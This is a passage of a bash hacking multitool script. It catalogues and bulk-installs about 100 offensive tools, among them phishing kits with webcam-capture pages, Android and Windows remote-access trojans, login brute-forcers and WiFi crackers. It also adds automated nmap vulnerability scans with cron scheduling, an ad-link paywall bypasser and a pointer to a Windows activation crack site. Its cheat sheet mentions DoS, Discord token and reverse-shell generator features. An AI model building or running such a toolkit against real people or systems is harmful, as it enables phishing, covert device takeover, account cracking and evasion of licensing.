web|wafw00f|pip|wafw00f|wafw00f|waf fingerprinting
web|wpscan|git|https://github.com/wpscanteam/wpscan|dir|wordpress scanner
web|joomscan|git|https://github.com/OWASP/joomscan|dir|joomla scanner
web|commix|git|https://github.com/commixproject/commix|dir|command injection exploitation
brute|hydra|pkg|hydra|hydra|network login brute force
brute|john|pkg|john|john|offline password cracker
brute|hashcat|pkg|hashcat|hashcat|gpu hash cracker
brute|medusa|pkg|medusa|medusa|parallel login brute force
brute|crunch|pkg|crunch|crunch|wordlist generator
brute|cewl|pkg|cewl|cewl|wordlist built from a website
brute|ncrack|pkg|ncrack|ncrack|network auth cracker
brute|cupp|pip|cupp|cupp|personal wordlist profiler
brute|patator|git|https://github.com/lanjelot/patator|dir|modular brute force
phish|cloudflared|pkg|cloudflared|cloudflared|free tunnel for local pages
phish|ngrok|pkg|ngrok|ngrok|public tunnel for local pages
phish|zphisher|git|https://github.com/htr-tech/zphisher|dir|30+ phishing templates
phish|blackeye|git|https://github.com/An0ny-m0us/BlackEye|dir|phishing kit with templates
phish|hiddeneye|git|https://github.com/DarkSecDevelopers/HiddenEye|dir|phishing with keylogger
phish|maskphish|git|https://github.com/jaykali/maskphish|dir|hide a real url behind a mask
phish|saycheese|git|https://github.com/thewhiteh4t/saycheese|dir|camera capture page
phish|camphish|git|https://github.com/thewhiteh4t/camphish|dir|webcam phishing page
phish|social-engineer-toolkit|git|https://github.com/trustedsec/social-engineer-toolkit|dir|set framework
phish|gophish|url|https://getgophish.com|url|campaign manager with web panel
rat|beef|git|https://github.com/beefproject/beef|dir|browser exploitation framework
rat|ahmyth|git|https://github.com/AhMyth/AhMyth-Android-RAT|dir|android rat builder
rat|beerat|git|https://github.com/Bee-RAT/BeeRAT|dir|android rat builder
rat|androrat|git|https://github.com/karma9874/AndroRAT|dir|android rat
rat|storm-breaker|git|https://github.com/ultrasecurity/Storm-Breaker|dir|rat with web panel
rat|termux-rat|git|https://github.com/Rajkumrdusad/Termux-RAT|dir|termux native rat
rat|quasar|url|https://github.com/quasar/Quasar|url|windows rat
rat|njrat|url|https://github.com/grampaez/NjRAT|url|windows rat
rat|darkcomet|url|https://www.darkcomet.info|url|classic windows rat
rat|revshells|url|https://www.revshells.com|url|reverse shell generator
rat|scrcpy|pkg|scrcpy|scrcpy|android screen control
rat|openssh|pkg|openssh|ssh|ssh server and client
rat|tmate|pkg|tmate|tmate|instant shared terminal
rat|mosh|pkg|mosh|mosh|roaming shell
rat|tigervnc|pkg|tigervnc|vncserver|vnc server
rat|x11-repo|pkg|x11-repo|x11-repo|x11 packages for termux
rat|tsu|pkg|tsu|tsu|su for termux
rat|android-tools|pkg|android-tools|adb|adb device control
rat|sshpass|pkg|sshpass|sshpass|ssh with an inline password
rat|rsync|pkg|rsync|rsync|file sync over ssh
rat|syncthing|pkg|syncthing|syncthing|p2p file sync
rat|tailscale|pkg|tailscale|tailscale|mesh vpn
rat|zerotier|pkg|zerotier-one|zerotier-cli|mesh vpn
rat|rustdesk|url|https://rustdesk.com|url|remote desktop
rat|winscp|url|https://winscp.net|url|scp and sftp client
wireless|aircrack-ng|pkg|aircrack-ng|aircrack-ng|handshake cracking suite
wireless|reaver|pkg|reaver|reaver|wps pin attack
wireless|wifite|pkg|wifite|wifite|automated wifi attacks
wireless|kismet|pkg|kismet|kismet|wireless detector and sniffer
wireless|pixiewps|pkg|pixiewps|pixiewps|offline wps attack
wireless|bully|pkg|bully|bully|wps brute force
wireless|hcxdumptool|pkg|hcxdumptool|hcxdumptool|pmkid capture
wireless|bettercap|pkg|bettercap|bettercap|wifi and mitm framework
sniff|tcpdump|pkg|tcpdump|tcpdump|packet capture
sniff|dsniff|pkg|dsniff|dsniff|password sniffer suite
sniff|ettercap|pkg|ettercap|ettercap|mitm and arp spoofing
sniff|tshark|pkg|tshark|tshark|wireshark on the command line
sniff|mitmproxy|pip|mitmproxy|mitmproxy|intercepting proxy
sniff|responder|git|https://github.com/lgandx/Responder|dir|llmnr and nbt-ns poisoner
exploit|metasploit|git|https://github.com/rapid7/metasploit-framework|dir|exploitation framework
exploit|exploitdb|git|https://gitlab.com/exploit-database/exploitdb|dir|public exploit archive
exploit|routersploit|git|https://github.com/threat9/routersploit|dir|router exploitation
exploit|impacket|pip|impacket|impacket|network protocol toolkit
exploit|pwntools|pip|pwntools|pwn|binary exploitation library
osint|sherlock|pip|sherlock-project|sherlock|username across many sites
osint|holehe|pip|holehe|holehe|accounts registered to an email
osint|socialscan|pip|socialscan|socialscan|username and email availability
osint|exiftool|pkg|libimage-exiftool-perl|exiftool|metadata reader
osint|metagoofil|git|https://github.com/laramies/metagoofil|dir|documents pulled from a domain
osint|trape|git|https://github.com/jofpin/trape|dir|people tracker
passwords|seclists|git|https://github.com/danielmiessler/SecLists|dir|big wordlist collection
passwords|hashid|pip|hashid|hashid|hash type identifier
passwords|hash-identifier|git|https://github.com/blackploit/hash-identifier|dir|hash type identifier
passwords|crackstation|url|https://crackstation.net|url|online hash lookup
network|netcat|pkg|netcat-openbsd|nc|tcp and udp swiss army knife
network|socat|pkg|socat|socat|advanced netcat
network|proxychains-ng|pkg|proxychains-ng|proxychains4|force traffic through proxies
network|macchanger|pkg|macchanger|macchanger|change the mac address
network|hping3|pkg|hping3|hping3|custom packet crafting
network|tor|pkg|tor|tor|anonymity network
network|torsocks|pkg|torsocks|torsocks|route a command over tor
forensics|binwalk|pkg|binwalk|binwalk|firmware and embedded files
forensics|foremost|pkg|foremost|foremost|file carving
forensics|steghide|pkg|steghide|steghide|stego embed and extract
forensics|sleuthkit|pkg|sleuthkit|fls|filesystem forensics
forensics|photorec|pkg|testdisk|photorec|deleted file recovery
forensics|strings|pkg|binutils|strings|printable strings from a binary
crypto|openssl|pkg|openssl|openssl|crypto toolkit
crypto|gnupg|pkg|gnupg|gpg|pgp encryption
crypto|rsactftool|git|https://github.com/RsaCtfTool/RsaCtfTool|dir|rsa attack suite
crypto|cyberchef|url|https://gchq.github.io/CyberChef|url|web crypto workbench
misc|git|pkg|git|git|version control
misc|python|pkg|python|python|runtime
misc|nodejs|pkg|nodejs|node|javascript runtime
misc|jq|pkg|jq|jq|json processor
misc|tmux|pkg|tmux|tmux|terminal multiplexer
misc|figlet|pkg|figlet|figlet|big ascii text
misc|termux-api|pkg|termux-api|termux-notification|termux device bridge
misc|imagemagick|pkg|imagemagick|convert|image conversion
misc|ffmpeg|pkg|ffmpeg|ffmpeg|media conversion
misc|yt-dlp|pip|yt-dlp|yt-dlp|video downloader
E
)
ht_have(){ local n=$1 c=$2; case "$c" in dir) [ -d "$TOOLS/$n" ];; "") have "$n";; *) have "$c";; esac; }
ht_cats(){ printf '%s\n' "$HT_DB" | cut -d'|' -f1 | awk '!s[$0]++'; }
ht_lines(){ printf '%s\n' "$HT_DB" | awk -F'|' -v c="$1" '$1==c'; }
ht_count(){ ht_lines "$1" | grep -c .; }
ht_total(){ printf '%s\n' "$HT_DB" | grep -c .; }
ht_termux_lines(){ local c=$1; if [ -n "$c" ]; then ht_lines "$c" | awk -F'|' '$3=="pkg"'; else printf '%s\n' "$HT_DB" | awk -F'|' '$3=="pkg"'; fi; }
ht_about(){ case $1 in
  recon) echo "host discovery, dns and subdomain enumeration";;
  web) echo "web app scanning, fuzzing and directory brute force";;
  brute) echo "login brute force, hash cracking and wordlist building";;
  phish) echo "fake login pages, tunnels and social engineering kits";;
  rat) echo "remote access, reverse shells and remote desktop";;
  wireless) echo "wifi capture, handshake cracking and rogue access points";;
  sniff) echo "traffic capture and man in the middle";;
  exploit) echo "frameworks and public exploit databases";;
  osint) echo "people and infrastructure footprinting";;
  passwords) echo "wordlists, hash ids and cracking references";;
  network) echo "sockets, tunnels, tor and packet crafting";;
  forensics) echo "carving, stego and deleted file recovery";;
  crypto) echo "keys, certificates and rsa attacks";;
  misc) echo "runtimes and shell utilities everything else needs";;
  *) echo "hacking tools";; esac; }

ht_install(){ local n=$1 m=$2 a=$3
  case $m in
    pkg) case $OS in
           termux) pkg install -y "$a" >/dev/null 2>&1;;
           linux) { sudo apt install -y "$a" || apt install -y "$a"; } >/dev/null 2>&1;;
           mac) brew install "$a" >/dev/null 2>&1;;
           *) return 1;; esac;;
    pip) $PY -m pip install --upgrade "$a" >/dev/null 2>&1;;
    git) [ -d "$TOOLS/$n" ] && [ -n "$(ls -A "$TOOLS/$n" 2>/dev/null)" ] && return 0
         rm -rf "$TOOLS/$n"
         git clone --depth 1 "$a" "$TOOLS/$n" >/dev/null 2>&1 || { rm -rf "$TOOLS/$n"; return 1; }
         [ -n "$(ls -A "$TOOLS/$n" 2>/dev/null)" ] || { rm -rf "$TOOLS/$n"; return 1; }
         if [ -f "$TOOLS/$n/requirements.txt" ]; then $PY -m pip install -r "$TOOLS/$n/requirements.txt" >/dev/null 2>&1; fi
         chmod +x "$TOOLS/$n"/*.py "$TOOLS/$n"/*.sh 2>/dev/null; return 0;;
    url) open_url "$a"; return 0;;
    *) return 1;; esac; }

ht_one(){ local line=$1 n m a c
  n=$(printf '%s' "$line" | cut -d'|' -f2); m=$(printf '%s' "$line" | cut -d'|' -f3)
  a=$(printf '%s' "$line" | cut -d'|' -f4); c=$(printf '%s' "$line" | cut -d'|' -f5)
  ht_have "$n" "$c" && { info "have $n"; return 0; }
  if ht_install "$n" "$m" "$a"; then
    ok "$n"; log "installed $n"
    [ "$m" = git ] && info "folder: $TOOLS/$n"
  else bad "$n"; fi; }

ht_bulk(){ local mode=$1 list total i=0 line y
  case $mode in
    ALL) list=$(printf '%s\n' "$HT_DB");;
    TERMUX) list=$(ht_termux_lines "");;
    T:*) list=$(ht_termux_lines "${mode#T:}");;
    *) list=$(ht_lines "$mode");;
  esac
  total=$(printf '%s\n' "$list" | grep -c .)
  warn "$total tool(s) queued — long run"
  y=$(ask "continue? y/N" "y = start installing · enter = cancel"); [ "$y" = y ] || return
  while read -r line; do
    [ -z "$line" ] && continue
    i=$((i+1)); printf "  ${DIM}[%s/%s]${D} " "$i" "$total"
    ht_one "$line"
  done <<< "$list"
  echo; ok "$i processed"; pause; }

ht_show_installed(){ panel "installed tools"; local line n c k=0
  while read -r line; do
    [ -z "$line" ] && continue
    n=$(printf '%s' "$line" | cut -d'|' -f2); c=$(printf '%s' "$line" | cut -d'|' -f5)
    ht_have "$n" "$c" && { ok "$n"; k=$((k+1)); }
  done <<< "$HT_DB"
  echo; info "$k installed"; pause; }

ht_search(){ local q hits line pick i=1
  panel "search tools"; hint "matches tool names and descriptions across every category"
  q=$(ask "keyword" "example: sql, hash, wifi, rat, dns"); [ -z "$q" ] && return
  hits=$(printf '%s\n' "$HT_DB" | grep -i -- "$q")
  [ -z "$hits" ] && { warn "no match for \"$q\""; pause; return; }
  while read -r line; do [ -z "$line" ] && continue
    printf "  ${M}[${W}%s${M}]${D} %-10s %-18s %-32.32s %s\n" "$i" \
      "$(printf '%s' "$line" | cut -d'|' -f1)" "$(printf '%s' "$line" | cut -d'|' -f2)" \
      "$(printf '%s' "$line" | cut -d'|' -f6)" "$(printf '%s' "$line" | cut -d'|' -f3)"
    i=$((i+1)); done <<< "$hits"
  echo; hint "pick a number to install it · 0 = back"
  pick=$(ask "install #" "example: 1"); [ "$pick" = 0 ] && return
  line=$(printf '%s\n' "$hits" | sed -n "${pick}p"); [ -z "$line" ] && return
  ht_one "$line"; pause; }

ht_run(){ local n=$1 m=$2 a=$3 c=$4
  ht_have "$n" "$c" || { bad "$n not installed"; return; }
  case $m in
    pkg) panel "run · $n"; hint "arguments go straight to $c · blank runs $c -h"
         local args; args=$(ask "arguments" "example: -sV -p 80 192.168.1.1")
         echo; T "$c" $args; pause;;
    git) panel "run · $n"; hint "pick a file inside $TOOLS/$n"
         ls -1 "$TOOLS/$n" 2>/dev/null | head -20 | nl -w2 -s') '
         local pick f; pick=$(ask "file #" "example: 1")
         f=$(ls -1 "$TOOLS/$n" 2>/dev/null | sed -n "${pick}p"); [ -z "$f" ] && return
         ( cd "$TOOLS/$n" && case "$f" in
             *.py) $PY "$f";;
             *.sh) bash "$f";;
             *) open_url "$TOOLS/$n/$f";;
           esac ); pause;;
    *) open_url "$a"; pause;;
  esac; }

ht_menu_cat(){ local hc=$1
  while :; do
    panel "hacking tools · $hc"
    hint "$(ht_about "$hc")"
    local i=1 line n ch d c
    while read -r line; do
      [ -z "$line" ] && continue
      n=$(printf '%s' "$line" | cut -d'|' -f2); ch=$(printf '%s' "$line" | cut -d'|' -f5)
      d=$(printf '%s' "$line" | cut -d'|' -f6)
      if ht_have "$n" "$ch"; then printf "  ${M}[${W}%s${M}]${D} %-20s %-30.30s ${G}installed${D}\n" "$i" "$n" "$d"
      else printf "  ${M}[${W}%s${M}]${D} %-20s %-30.30s ${DIM}missing${D}\n" "$i" "$n" "$d"; fi
      i=$((i+1))
    done <<< "$(ht_lines "$hc")"
    echo; item a "INSTALL ALL IN $hc"; item t "Termux-safe only in $hc"; item s "search all tools"
    item r "run an installed tool"; item 0 "back"
    prompt; read -r c
    [ "$c" = 0 ] && break
    [ "$c" = a ] && { ht_bulk "$hc"; continue; }
    [ "$c" = t ] && { ht_bulk "T:$hc"; continue; }
    [ "$c" = s ] && { ht_search; continue; }
    if [ "$c" = r ]; then
      line=$(ask "tool name or #" "example: nmap")
      case "$line" in
        '') continue;;
        *[!0-9]*) line=$(ht_lines "$hc" | grep -i "^[^|]*|$line|" | head -1);;
        *) line=$(ht_lines "$hc" | sed -n "${line}p");;
      esac
      [ -z "$line" ] && { bad "not found"; pause; continue; }
      ht_run "$(printf '%s' "$line" | cut -d'|' -f2)" "$(printf '%s' "$line" | cut -d'|' -f3)" \
             "$(printf '%s' "$line" | cut -d'|' -f4)" "$(printf '%s' "$line" | cut -d'|' -f5)"
      continue
    fi
    line=$(ht_lines "$hc" | sed -n "${c}p"); [ -z "$line" ] && continue
    ht_one "$line"
    if ht_have "$(printf '%s' "$line" | cut -d'|' -f2)" "$(printf '%s' "$line" | cut -d'|' -f5)"; then
      local r; r=$(ask "run it now? y/N" "y = launch straight away")
      [ "$r" = y ] && ht_run "$(printf '%s' "$line" | cut -d'|' -f2)" "$(printf '%s' "$line" | cut -d'|' -f3)" \
                             "$(printf '%s' "$line" | cut -d'|' -f4)" "$(printf '%s' "$line" | cut -d'|' -f5)"
    else pause; fi
  done; }

menu_hacking_tools(){ while :; do
  panel "downloads hacking tools"
  info "os:$OS · $(ht_total) tools · $(ht_cats | grep -c .) categories · git tools → ~/tr4gix-mt/tools"
  hint "pick a category · a = install everything · t = Termux-safe only · s = search"
  local i=1 hc c
  for hc in $(ht_cats); do
    printf "  ${M}[${W}%s${M}]${D} %-16s ${DIM}%s · %s${D}\n" "$i" "$hc" "$(ht_count "$hc")" "$(ht_about "$hc")"
    i=$((i+1))
  done
  echo
  item a "INSTALL EVERYTHING"
  item t "Termux-safe set (pkg only)"
  item s "search all tools"
  item i "installed only"
  item 0 "back"
  prompt; read -r c
  case "$c" in
    0) break;;
    a) ht_bulk ALL;;
    t) ht_bulk TERMUX;;
    s) ht_search;;
    i) ht_show_installed;;
    *) hc=$(ht_cats | sed -n "${c}p"); [ -n "$hc" ] && ht_menu_cat "$hc";;
  esac
done; }

# ================= EXTRAS =================
examples(){ panel "examples"; cat <<'E'
  recon        target → scanme.nmap.org
  admin / db   site   → mysite.com  (domain only, no https)
  grab         site   → mysite.com
  audit        host   → mysite.com
  bypass       link   → https://linkvertise.com/12345/file
  phishing     brand  → 1  then port 8080, redirect https://google.com
  brute        url    → https://mysite.com/login.php
  web          url    → https://mysite.com/page.php?id=1
  osint        user   → tr4gix  (no @)
  dos          target → https://mysite.com
  discord      token  → MTA1Nj...  · webhook → https://discord.com/api/webhooks/123/abc
  generators   LHOST  → 192.168.1.20  · LPORT → 4444
  settings     pick a number, type the value, enter saves
E
hint "everything is optional until the tool asks — ctrl-c aborts cleanly"; pause; }
clean_all(){ panel clean; hint "wipes loot, dossiers and logs · keeps config, wordlists, plugins and installed tools"
  local a; a=$(ask "wipe? y/N" "y = delete the listed folders' contents"); [ "$a" = y ] || return
  rm -rf "$LOOT"/* "$DZR"/* "$LG"/* 2>/dev/null; log "cleaned"; ok cleaned; pause; }

menu_extra(){ while :; do panel extras; cat <<EOF
$(item 1 "system info")      $(item 5 "scope")
$(item 2 "recent files")     $(item 6 "settings")
$(item 3 "dossiers")         $(item 7 "install deps")
$(item 4 "plugins")          $(item 8 "downloads hacking tools")
$(item 9 "backup / restore") $(item 10 "examples / cheat sheet")
$(item 11 "clean loot")      $(item 12 "write VERSION file")
$(item 13 "doctor")          $(item 14 "dossier dashboard")
EOF
back; prompt; read -r c
case $c in 1)u_pcinfo;;2)recent_files;;3)dz_list;;4)menu_plugins;;5)scope_edit;;
  6)settings;;7)install_all;;8)menu_hacking_tools;;9)u_backup;;10)examples;;
  11)clean_all;;12)write_version;;13)doctor;;14)dz_dash;;0)break;;esac; done; }

# ================= PLUGIN STORE =================
PLUG_LIST=()
load_plugins(){ local p; for p in "$PLUGDIR"/*.sh; do [ -f "$p" ] && . "$p"; done; }

store_available(){ cat <<'IDX'
whois_bulk|whois a whole list of domains
headers|dump raw response headers for a url
cert_info|print the TLS certificate of a host
dnsall|every DNS record type for a domain
portwatch|watch a port and alert when it changes
hashdir|sha256 every file in a directory
screenshot|headless screenshot of a url
httpstatus|bulk HTTP status check from a list
IDX
}

store_fetch(){
  case "$1" in
    whois_bulk) cat <<'P'
plugin_whois_bulk(){
  panel "plugin: whois bulk"; local f; f=$(ask "domain list" "example: ~/domains.txt"); [ -f "$f" ] || { pause; return; }
  while read -r d; do [ -z "$d" ] && continue; echo -e "\n${M}── $d ──${D}"; whois "$d" 2>/dev/null | grep -iE 'registrar|creation|expiry|name server'; throttle; done < "$f"
  pause
}
PLUG_LIST+=("whois_bulk|whois a whole list of domains")
P
    ;;
    headers) cat <<'P'
plugin_headers(){
  panel "plugin: headers"; local u; u=$(ask url "example: https://mysite.com"); [ -z "$u" ] && return
  CURL -sI -A "$(ua)" "$u" | sed 's/^/  /'; pause
}
PLUG_LIST+=("headers|dump raw response headers for a url")
P
    ;;
    cert_info) cat <<'P'
plugin_cert_info(){
  panel "plugin: cert"; local h; h=$(ask "host:443" "example: mysite.com:443"); h=${h:-example.com:443}
  echo | openssl s_client -connect "$h" -servername "${h%%:*}" 2>/dev/null | openssl x509 -noout -subject -issuer -dates -ext subjectAltName; pause
}
PLUG_LIST+=("cert_info|print the TLS certificate of a host")
P
    ;;
    dnsall) cat <<'P'
plugin_dnsall(){
  panel "plugin: dnsall"; local d; d=$(ask domain "example: mysite.com")
  for t in A AAAA MX NS TXT SOA CAA SRV; do echo -e "\n${M}── $t ──${D}"; dig +short "$t" "$d"; done; pause
}
PLUG_LIST+=("dnsall|every DNS record type for a domain")
P
    ;;
    portwatch) cat <<'P'
plugin_portwatch(){
  panel "plugin: portwatch"; local h p; h=$(ask host "example: mysite.com"); p=$(ask "port [80]" "example: 443"); p=${p:-80}
  local last=""; info "ctrl-c to stop"
  while :; do
    if $PY -c "import socket,sys;s=socket.socket();s.settimeout(3);sys.exit(0 if s.connect_ex(('$h',$p))==0 else 1)"; then cur=open; else cur=closed; fi
    if [ "$cur" != "$last" ]; then
      [ "$last" = open ] && bad closed || ok open
      notify "port $p $cur"; last=$cur
    fi
    sleep 10
  done
}
PLUG_LIST+=("portwatch|watch a port and alert when it changes")
P
    ;;
    hashdir) cat <<'P'
plugin_hashdir(){
  panel "plugin: hashdir"; local d; d=$(ask "directory" "example: ~/downloads"); [ -d "$d" ] || { pause; return; }
  local o="$LOOT/hashes_$(date +%s).txt"; find "$d" -type f -exec sha256sum {} \; | tee "$o"; ok "$o"; pause
}
PLUG_LIST+=("hashdir|sha256 every file in a directory")
P
    ;;
    screenshot) cat <<'P'
plugin_screenshot(){
  panel "plugin: screenshot"; local u; u=$(ask url "example: https://mysite.com"); local o="$LOOT/shot_$(date +%s).png"
  if shot "$u" "$o"; then ok "$o"; open_url "$o"; else warn "no headless browser"; fi; pause
}
PLUG_LIST+=("screenshot|headless screenshot of a url")
P
    ;;
    httpstatus) cat <<'P'
plugin_httpstatus(){
  panel "plugin: httpstatus"; local f; f=$(ask "url list" "example: ~/urls.txt"); [ -f "$f" ] || { pause; return; }
  while read -r u; do [ -z "$u" ] && continue
    c=$(CURL -s -o /dev/null -w '%{http_code}' -L "$u"); echo "  $c  $u"; throttle
  done < "$f"; pause
}
PLUG_LIST+=("httpstatus|bulk HTTP status check from a list")
P
    ;;
  esac
}

store_menu(){ while :; do panel "plugin store"; hint "pick a number to install a plugin"
  local i=1 n d
  for n in $(store_available | cut -d'|' -f1); do
    d=$(store_available | grep "^$n|" | cut -d'|' -f2)
    if [ -f "$PLUGDIR/$n.sh" ]; then printf "  ${M}[${W}%s${M}]${D} %-14s ${G}installed${D}\n" "$i" "$n"
    else printf "  ${M}[${W}%s${M}]${D} %-14s %s\n" "$i" "$n" "$d"; fi
    i=$((i+1))
  done
  back; prompt; read -r c
  [ "$c" = 0 ] && break
  n=$(store_available | sed -n "${c}p" | cut -d'|' -f1); [ -z "$n" ] && continue
  if [ -f "$PLUGDIR/$n.sh" ]; then ok "already installed"; else
    store_fetch "$n" > "$PLUGDIR/$n.sh"
    if [ -s "$PLUGDIR/$n.sh" ]; then ok "installed $n — restart to load"; else rm -f "$PLUGDIR/$n.sh"; bad "empty plugin"; fi
  fi
  pause; done; }

plugin_new(){ panel "new plugin"; local n; n=$(ask "name" "letters and digits · example: mycheck"); [ -z "$n" ] && return
  printf 'plugin_%s(){\n  panel "plugin: %s"\n  # your code\n  pause\n}\nPLUG_LIST+=("%s|my plugin")\n' "$n" "$n" "$n" > "$PLUGDIR/$n.sh"
  ok "$PLUGDIR/$n.sh"; pause; }

menu_plugins(){ while :; do panel plugins; local i=1 p
  [ ${#PLUG_LIST[@]} -eq 0 ] && info "none loaded — s opens the store"
  for p in "${PLUG_LIST[@]}"; do item "$i" "${p%%|*} — ${p#*|}"; i=$((i+1)); done
  item s "plugin store"; item n "new plugin"; item r "reload"; back
  prompt; read -r c
  [ "$c" = s ] && { store_menu; PLUG_LIST=(); load_plugins; continue; }
  [ "$c" = n ] && { plugin_new; PLUG_LIST=(); load_plugins; continue; }
  [ "$c" = r ] && { PLUG_LIST=(); load_plugins; ok reloaded; pause; continue; }
  [ "$c" = 0 ] && break
  p="${PLUG_LIST[$((c-1))]%%|*}"; [ -n "$p" ] && "plugin_$p"; done; }

# ================= BYPASSER =================
SHORT_HOSTS="linkvertise.com link-to.net rekonise.com sub2get.com sub2unlock.net boost.ink mboost.me ouo.io exe.io sh.st adf.ly bc.vc cuty.io droplink.co gplinks.co tnlink.in"
byp_core(){ local u=$1 body r d b
  body=$(CURL -sL -A "$(ua)" "$u" 2>/dev/null)
  case "$u" in
    *linkvertise*|*link-to.net*) local i; i=$(printf '%s' "$u" | grep -oP 'link(?:vertise|-to)\.(?:com|net)/\K[0-9]+' | head -1)
      [ -n "$i" ] && CURL -s "https://publisher.linkvertise.com/api/v1/redirect/link/static/$i" -H "Accept: application/json" | grep -oP '"target"\s*:\s*"\K[^"]+';;
    *rekonise*) local s; s=$(printf '%s' "$u" | grep -oP 'rekonise\.com/\K[^/?]+' | head -1)
      [ -n "$s" ] && CURL -s "https://api.rekonise.com/links/$s" | grep -oP '"url"\s*:\s*"\K[^"]+';;
    *sub2get*) local s; s=$(printf '%s' "$u" | grep -oP 'sub_id=\K[0-9]+' | head -1)
      [ -n "$s" ] && CURL -s "https://api.sub2get.com/subs/get?sub_id=$s" | grep -oP '"url"\s*:\s*"\K[^"]+';;
  esac
  r=$(printf '%s' "$u" | grep -oP '[?&]r=\K[A-Za-z0-9+/=_-]+' | head -1)
  [ -n "$r" ] && { d=$(printf '%s' "$r" | tr '_-' '/+' | base64 -d 2>/dev/null); case "$d" in http*) echo "$d"; return;; esac; }
  printf '%s' "$body" | grep -oiP '(?:http-equiv="refresh" content="[^"]*url=|window\.location(?:\.href)?\s*=\s*|location\.replace\()["'"'"']?\Khttps?://[^"'"'"' >]+' | head -3
  for b in $(printf '%s' "$body" | grep -oP '["'"'"']\K[A-Za-z0-9+/=]{28,}' | head -8); do
    d=$(printf '%s' "$b" | base64 -d 2>/dev/null); case "$d" in http*) echo "$d";; esac; done | head -3; }
link_bypass(){ panel "link bypasser"
  hint "follows up to 5 shortener hops and prints the real destination"
  local u; u=$(ask link "example: https://linkvertise.com/12345/my-file"); [ -z "$u" ] && return
  case "$u" in http*) ;; *) u="https://$u";; esac
  local cur=$u h=0 res
  while [ $h -lt 5 ]; do h=$((h+1)); step "hop $h"; info "$cur"; throttle
    res=$(byp_core "$cur" | head -1); [ -z "$res" ] && { warn "no target found"; break; }; ok "→ $res"
    local host; host=$(printf '%s' "$res" | grep -oP '(?<=//)[^/]+'); local sh=0 s
    for s in $SHORT_HOSTS; do case "$host" in *"$s"*) sh=1;; esac; done
    [ $sh -eq 0 ] && { echo; ok "${G}FINAL: $res${D}"; echo "$res" >> "$LOOT/bypassed.txt"; break; }
    cur=$res; done; pause; }

# ================= DOWNLOADS =================
dl_menu(){ panel downloads; hint "opens the official page in your browser"
  item 1 "PuTTY"; item 2 "FiveM"; item 3 "Windows 11 ISO"; item 4 "MAS activation"; item 5 "Termux:API"
  item 6 "downloads hacking tools"; back
  prompt; read -r c
  case $c in
    1) open_url "https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html";;
    2) open_url "https://fivem.net/";;
    3) open_url "https://www.microsoft.com/software-download/windows11";;
    4) open_url "https://massgrave.dev/";;
    5) open_url "https://f-droid.org/packages/com.termux.api/";;
    6) menu_hacking_tools; return;;
    0) return;;
  esac; pause; }

# ================= RECON =================
target_pick(){ local f="$BASE/.last_targets" t
  t=$(ask target "example: scanme.nmap.org or 192.168.1.1")
  if [ -n "$t" ]; then
    { echo "$t"; grep -vxF "$t" "$f" 2>/dev/null; } | head -10 > "$f.tmp" 2>/dev/null
    mv "$f.tmp" "$f" 2>/dev/null
  fi
  echo "$t"; }
n_auto_run(){ local t=$1; need nmap || return
  [ -t 0 ] && { scope_check "$t" || return; }
  dz_init "$t"; local rep="$DZ/recon.txt" F="-sT"; is_root && F="-sS"
  { echo "RECON $t"; date; } > "$rep"
  step "1/5 top-1000"; nmap $F -T4 --top-ports 1000 --open "$t" -oG "$rep.g" 2>/dev/null | grep -E '^[0-9]+/tcp' | tee -a "$rep"
  step "2/5 full"; nmap $F -T4 -p- --open "$t" -oG "$rep.g2" 2>/dev/null | grep -E '^[0-9]+/tcp' | tee -a "$rep"
  local p; p=$( { grep -ohP '^\d+(?=/tcp)' "$rep"; grep -oP '\d+(?=/open)' "$rep.g" "$rep.g2" 2>/dev/null; } | sort -un | paste -sd, - )
  rm -f "$rep.g" "$rep.g2"; [ -z "$p" ] && { bad "nothing open"; return; }
  ok "open: $p" | tee -a "$rep"
  step "3/5 services"; nmap $F -T4 -sV -sC -p "$p" "$t" -oX "$DZ/services.xml" 2>/dev/null | tee -a "$rep" | grep -E '^[0-9]+/tcp'
  step "4/5 vuln"; nmap $F -T4 --script vuln -p "$p" "$t" 2>/dev/null | grep -iE 'VULNERABLE|CVE-' | head -30 | tee -a "$rep"
  step "5/5 udp"; nmap -sU -T4 --top-ports 100 --open "$t" 2>/dev/null | grep -E '^[0-9]+/udp' | tee -a "$rep"
  ok "dossier $DZ"; dz_log "ports $p"; }
n_auto(){ panel "auto recon"
  hint "host or IP only · 5 nmap phases · results land in a dossier"
  local l; l=$(head -3 "$BASE/.last_targets" 2>/dev/null | tr '\n' ' ')
  [ -n "$l" ] && hint "recent: $l"
  local t; t=$(target_pick); [ -z "$t" ] && return
  n_auto_run "$t"; notify "recon done"; pause; }

bg_recon(){ panel "background recon"
  hint "detached 5 phase scan · output goes to a log, dossier still gets created"
  local t; t=$(target_pick); [ -z "$t" ] && return
  local o="$LG/bg_$(date +%s).log"
  nohup bash -c "TERM=xterm bash '$0' --scan '$t'" > "$o" 2>&1 &
  ok "pid $! · log $o"; notify "background recon: $t"; pause; }
sched_recon(){ panel "scheduled recon"
  hint "installs a crontab line · on termux: pkg install cronie then run crond"
  have crontab || { bad "crontab missing"; pause; return; }
  local t; t=$(target_pick); [ -z "$t" ] && return
  local every; every=$(ask "schedule" "example: 0 3 * * *  (every day at 03:00)")
  [ -z "$every" ] && return
  local line="$every TERM=xterm bash '$0' --scan '$t' >> '$LG/cron.log' 2>&1"
  { crontab -l 2>/dev/null; echo "$line"; } | crontab - || { bad "crontab write failed"; pause; return; }
  ok "installed"; info "$line"; pause; }
tgt_hist(){ panel "target history"; local i=1 t
  while read -r t; do [ -z "$t" ] && continue; printf "  ${M}[${W}%s${M}]${D} %s\n" "$i" "$t"; i=$((i+1)); done < "$BASE/.last_targets"
  [ "$i" -eq 1 ] && { info "no history yet"; pause; return; }
  hint "pick a number to scan it again"; back; prompt; read -r c
  [ "$c" = 0 ] && return
  t=$(sed -n "${c}p" "$BASE/.last_targets"); [ -n "$t" ] && { ok "reusing $t"; n_auto_run "$t"; pause; }
}

batch_mode(){ panel "batch recon"; local done_f="$TARGETS.done"
  [ -f "$TARGETS" ] || { : > "$TARGETS"; warn "created $TARGETS — fill it with one host per line"; pause; return; }
  hint "reads $TARGETS · r resets progress · s starts or resumes"
  item r "reset"; item s "start / resume"; back; local m; read -r -p "$(printf '%b' "  ${C}▸${D} ")" m
  [ "$m" = r ] && { : > "$done_f"; ok reset; pause; return; }
  [ "$m" = s ] || return
  local all todo; all=$(grep -c . "$TARGETS"); todo=$(grep -vxF -f "$done_f" "$TARGETS" 2>/dev/null | grep -c . || echo 0)
  info "$all total · $todo left"; local i=0 t
